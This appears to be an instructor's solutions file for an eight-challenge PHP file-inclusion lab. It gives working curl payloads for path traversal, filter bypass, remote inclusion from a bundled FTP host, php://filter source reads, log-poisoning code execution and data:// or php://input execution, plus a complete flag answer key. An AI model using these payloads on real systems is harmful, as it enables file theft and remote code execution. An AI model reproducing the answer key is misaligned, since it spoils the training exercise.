# Solutions — LFI/RFI Lab

Internal reference. Do not share with candidates.
All commands assume the lab is running at `http://localhost:9091`.

---

## Challenge 1 — Basic LFI (Easy)

**Bug:** `?page=` is passed directly to `include()`. No filtering at all.

**Discovery:** Target filename is not given. Fuzz for it using the bundled wordlist.
```bash
ffuf -w wordlists/lfi-targets.txt -u 'http://localhost:9091/challenge/1/?page=/FUZZ' -mr 'FLAG'
```

**Exploit:**
```bash
curl "http://localhost:9091/challenge/1/?page=/app_secret.txt"
```

**Flag:** `FLAG{lfi_basic_passwd_read}`

---

## Challenge 2 — LFI + Extension Append (Easy)

**Bug:** App appends `.php` to your input, but a fallback code path includes
the raw path with no suffix — bypassing the extension restriction entirely.

**Discovery:** This challenge depends on Challenge 6. The target filename
(`lfi_secret2.txt`) only appears inside a comment in Challenge 6's source code.
Solve Challenge 6 first (see below), decode its base64 output, and read the comment.

**Exploit (after discovering the filename via Challenge 6):**
```bash
curl "http://localhost:9091/challenge/2/?page=../../../../../../lfi_secret2.txt"
```

**Flag:** `FLAG{extension_append_bypass}`

---

## Challenge 3 — Directory Listing (Easy)

**Bug:** Apache `Options +Indexes` is enabled on `/challenge/3/files/`.

**Discovery:** No fuzzing needed — just browse the directory.
```bash
curl "http://localhost:9091/challenge/3/files/"
```

**Exploit:**
```bash
curl "http://localhost:9091/challenge/3/files/flag.txt"
```

**Flag:** `FLAG{dir_listing_secrets}`

---

## Challenge 4 — Blacklist Bypass (Medium)

**Bug:** `str_replace('../', '')` strips the traversal sequence, but only once
per occurrence — nesting it (`....//`) leaves a usable `../` behind. There's also
no `file_exists()` guard, so failed `include()` calls throw a PHP warning that
leaks the real resolved filesystem path.

**Discovery — step 1: find the base directory.**
Send any harmless value and read the warning in the JSON `output` field:
```bash
curl "http://localhost:9091/challenge/4/?page=test"
```
The warning will show something like:
```
include(templates/test): Failed to open stream...
```
This confirms the app resolves your input relative to `templates/` inside
`/var/www/html/challenge/4/`.

**Discovery — step 2: find the right traversal depth.**
The target file (`lfi_secret4.txt`) lives at filesystem root (`/lfi_secret4.txt`).
From `/var/www/html/challenge/4/templates/`, that's 6 directory levels up.
Each `....//` block survives one pass of `str_replace('../', '')` and becomes `../`.
So you need 6 blocks of `....//`.

**Exploit:**
```bash
curl "http://localhost:9091/challenge/4/?page=....//....//....//....//....//....//lfi_secret4.txt"
```

**Flag:** `FLAG{blacklist_str_replace_bypass}`

---

## Challenge 5 — RFI Protocol Bypass (Medium)

**Bug:** `http://` and `https://` are blocked by a regex filter, but `include()`
still honors other schemes such as `ftp://`.

**Discovery:** A payload-hosting FTP server is bundled with this lab as a second
Docker service (`rfi-host`), serving `flag.php`. No external infrastructure needed —
just use `docker-compose up` (not plain `docker run`) so both containers start.

**Exploit:**
```bash
curl "http://localhost:9091/challenge/5/?url=ftp://rfi-host/flag.php"
```

**Flag:** `FLAG{rfi_protocol_bypass}`

---

## Challenge 6 — php://filter Wrapper (Medium)

**Bug:** The app blocks `..` traversal, but does not block PHP stream wrappers.
`php://filter` can transform a file's bytes (e.g. to base64) without ever
executing it as PHP — defeating the "we only include, never display source" assumption.

**Discovery:** Hit the endpoint with no `page` value to get the hint, which states
the target filename outright (`secret_config.php`):
```bash
curl "http://localhost:9091/challenge/6/"
```

**Exploit:**
```bash
curl "http://localhost:9091/challenge/6/?page=php://filter/convert.base64-encode/resource=secret_config.php"
```
Decode the `output` field's base64 value:
```bash
echo "<base64_output_from_response>" | base64 -d
```
The decoded source contains both the flag and a comment revealing Challenge 2's
target filename (`lfi_secret2.txt`).

**Flag:** `FLAG{php_filter_base64}`

---

## Challenge 7 — Log Poisoning via LFI (Hard)

**Bug:** The app logs the raw `User-Agent` header to a log file with no
sanitization. Including that log file via LFI executes whatever was in the header
as PHP — a two-step poison-then-trigger chain.

**Discovery:** The target file path (`/var/lfilab_rce_secret.txt`) is given directly
in the hint JSON. The point of this challenge is proving real code execution, not
finding a filename — submitting the flag string yourself in the payload would prove
nothing, so the flag lives in a file your injected code must read server-side.

**Exploit — step 1: poison the log.**
Inject PHP code into the `User-Agent` header:
```bash
curl -A '<?php readfile("/var/lfilab_rce_secret.txt"); ?>' "http://localhost:9091/challenge/7/"
```

**Exploit — step 2: trigger execution.**
Include the now-poisoned log file:
```bash
curl "http://localhost:9091/challenge/7/?page=/var/log/lfilab/app.log"
```
The flag appears in the `output` field, inside the log line your payload was written to.

**Flag:** `FLAG{log_poisoning_rce}`

---

## Challenge 8 — data:// & php://input Wrappers (Hard)

**Bug:** The app blocks `..` traversal but not stream wrappers that don't touch
the filesystem at all — `data://` (inline data URI) and `php://input` (raw POST
body) both let you execute arbitrary PHP with no file ever written to disk.

**Discovery:** The target file path (`/var/lfilab_wrapper_secret.txt`) is given
directly in the hint JSON, same reasoning as Challenge 7 — the test is the wrapper
technique, not file-hunting.

**Exploit — Method A: `data://`**

First, base64-encode your payload:
```bash
echo -n '<?php readfile("/var/lfilab_wrapper_secret.txt"); ?>' | base64 -w0
# → PD9waHAgcmVhZGZpbGUoIi92YXIvbGZpbGFiX3dyYXBwZXJfc2VjcmV0LnR4dCIpOyA/Pg==
```
Then request it. Use `-G --data-urlencode` so curl doesn't mishandle the `;` and `,`
characters in the URL:
```bash
curl -G "http://localhost:9091/challenge/8/" \
  --data-urlencode "page=data://text/plain;base64,PD9waHAgcmVhZGZpbGUoIi92YXIvbGZpbGFiX3dyYXBwZXJfc2VjcmV0LnR4dCIpOyA/Pg=="
```

**Exploit — Method B: `php://input`**
```bash
curl -X POST "http://localhost:9091/challenge/8/?page=php://input" \
  --data '<?php readfile("/var/lfilab_wrapper_secret.txt"); ?>'
```

Either method returns the flag in the `output` field.

**Flag:** `FLAG{php_input_wrapper}`

---

## Quick Reference — All Flags

| # | Flag |
|---|------|
| 1 | `FLAG{lfi_basic_passwd_read}` |
| 2 | `FLAG{extension_append_bypass}` |
| 3 | `FLAG{dir_listing_secrets}` |
| 4 | `FLAG{blacklist_str_replace_bypass}` |
| 5 | `FLAG{rfi_protocol_bypass}` |
| 6 | `FLAG{php_filter_base64}` |
| 7 | `FLAG{log_poisoning_rce}` |
| 8 | `FLAG{php_input_wrapper}` |
